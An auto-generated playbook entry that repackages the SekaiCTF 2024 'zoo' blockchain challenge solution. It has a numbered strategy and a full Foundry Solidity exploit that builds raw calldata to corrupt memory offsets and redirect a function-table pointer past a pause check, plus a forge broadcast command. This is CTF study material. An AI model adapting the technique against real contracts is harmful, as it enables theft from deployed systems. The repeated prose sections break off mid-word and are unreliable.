# zoo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FEFBB507BDE66EE6`
> Repository: project-sekai-ctf/sekaictf-2024
> Original path: blockchains/zoo/solution/README.md
> Source: https://github.com/project-sekai-ctf/sekaictf-2024/blob/e7c9183860a846dd2c4e0d1fd5d5a1fe468e1244/blockchains/zoo/solution/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Sekaictf 2024
**Difficulty:** 

## Description

You can check detail in my blog-2024-SekaiCTF/) 1. add a fake_animal with the target index in the name, and set its index to 0x400 (the offset of the first animal). 2. delete first index to set the 7th offset to 0x400 (offset of first animal) 3. edit 7th type (first animal) to 0x80 (function table offset) 4. delete first index to set the 7th offset to 0x80 (offset of function table) 5. edit 7th type (offset of function_table) to 0x323 (over the pause check logic) 6. edit 6th type (0x400) to 0x300 (offset of local_animal) 7. delete first index to set the 7th offset to local_animal 8. edit 7th type (first offset of local_animal) to 0x460 (offset of fake_animal) 9. only one animal was added, bu

## Concept

You can check detail in my blog-2024-SekaiCTF/) 1. add a fake_animal with the target index in the name, and set its index to 0x400 (the offset of the first animal). 2. delete first index to set the 7th offset to 0x400 (offset of first animal) 3. edit 7th type (first animal) to 0x80 (function table offset) 4. delete first index to set the 7th offset to 0x80 (offset of function table) 5. edit 7th type (offset of function_table) to 0x323 (over the pause check logic) 6. edit 6th type (0x400) to 0x300 (offset of local_animal) 7. delete first index to set the 7th offset to local_animal 8. edit 7th type (first offset of local_animal) to 0x460 (offset of fake_animal) 9. only one animal was added, bu

## Objective

Reproduce the documented solution for zoo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solve.s.sol & solve.sh
- Solve.s.sol & solve.sh (command 2)

## Phases

### exploitation: Solve.s.sol & solve.sh

flag: <REDACTED_FLAG>

```solidity
pragma solidity ^0.8.25;

import {Script, console2} from "forge-std/Script.sol";

interface Setup {
    function zoo() external view returns (address);
    function isSolved() external view returns (bool);
}

contract Solve is Script {
    function run() public {
        vm.startBroadcast();
        Setup setup = Setup(vm.envAddress("SETUP"));
        console2.log("setup", address(setup));
        address zoo = setup.zoo();
        console2.log("zoo", address(zoo));

        // ADD(1) | IDX(1) | NAME_LENGTH(2) | TYPE(2) | NAME(NAME_LENGTH)
        // EDIT(1) | IDX(1) | EDIT_TYPE(1) | NAME_LENGTH(2) | NAME(NAME_LENGTH)
        // EDIT{1) | IDX(1) | EDIT_TYPE(1) | NEW_TYPE(2)
        // DEL(1) | IDX(1)

        // function pointer: 0x80 ( 0x312 )
        // local animal : 0x300
        // first animal: 0x320
        // first alloc : 0x420
        // fake_animal : 0x460
        // 0x323 : over pause

        uint256 target_idx = uint256(int256(-1)) - uint256(keccak256(abi.encode(2)));
        uint16 target_jmp = 0x323;
        uint16 function_table = 0x80;
        uint16 first_alloc = 0x400;
        uint16 local_animal = 0x300;
        uint16 fake_animal_idx = 0x460;
        target_idx /= 2;
        target_idx += 1;

        bytes memory call = "";
        bytes memory fake_animal = abi.encodePacked(uint256(target_idx), uint256(0x20), hex"41414141");
        call = abi.encodePacked(call, uint8(0x10),uint8(0x00),uint16(fake_animal.length),uint16(first_alloc), fake_animal);
        call = abi.encodePacked(call, hex"3000");
        call = abi.encodePacked(call, uint8(0x20),uint8(0x07),uint8(0x22), uint16(function_table));
        call = abi.encodePacked(call, hex"3000");
        call = abi.encodePacked(call, uint8(0x20),uint8(0x07),uint8(0x22), uint16(target_jmp));
        call = abi.encodePacked(call, uint8(0x20),uint8(0x06),uint8(0x22), uint16(local_animal));
        call = abi.encodePacked(call, hex"3000");
        call = abi.encodePacked(call, uint8(0x20),uint8(0x07),uint8(0x22), uint16(fake_animal_idx));
        call = abi.encodePacked(call, uint8(0x10),uint8(0x01),uint16(4),uint16(0x00),hex"41414141");
        call = abi.encodePacked(call, uint8(0x10),uint8(0x01),uint16(4),uint16(0x00),hex"41414141");
        call = abi.encodePacked(call, uint8(0x10),uint8(0x01),uint16(4),uint16(0x00),hex"41414141");

        uint256 length = call.length;
        console2.log("length", length);
        uint256 target = 0x200 - length;
        for (uint i = 0; i < target; i++) {
            call = abi.encodePacked(call, hex"ba");
        }
        (bool success, bytes memory out) = address(zoo).call(call);
        console2.log("solved?", setup.isSolved());
        assert(setup.isSolved());
        vm.stopBroadcast();
    }
}
```

### exploitation: Solve.s.sol & solve.sh (command 2)

flag: <REDACTED_FLAG>

```bash
export RPC=
export PVKEY=
export SETUP=

forge init --force .
forge script --broadcast --rpc-url $RPC --private-key $PVKEY ./Solve.s.sol:Solve --evm-version cancun
```

## Source

- Repository: `project-sekai-ctf/sekaictf-2024`
- Path: `blockchains/zoo/solution/README.md`
- Commit: `e7c9183860a846dd2c4e0d1fd5d5a1fe468e1244`
- URL: https://github.com/project-sekai-ctf/sekaictf-2024/blob/e7c9183860a846dd2c4e0d1fd5d5a1fe468e1244/blockchains/zoo/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
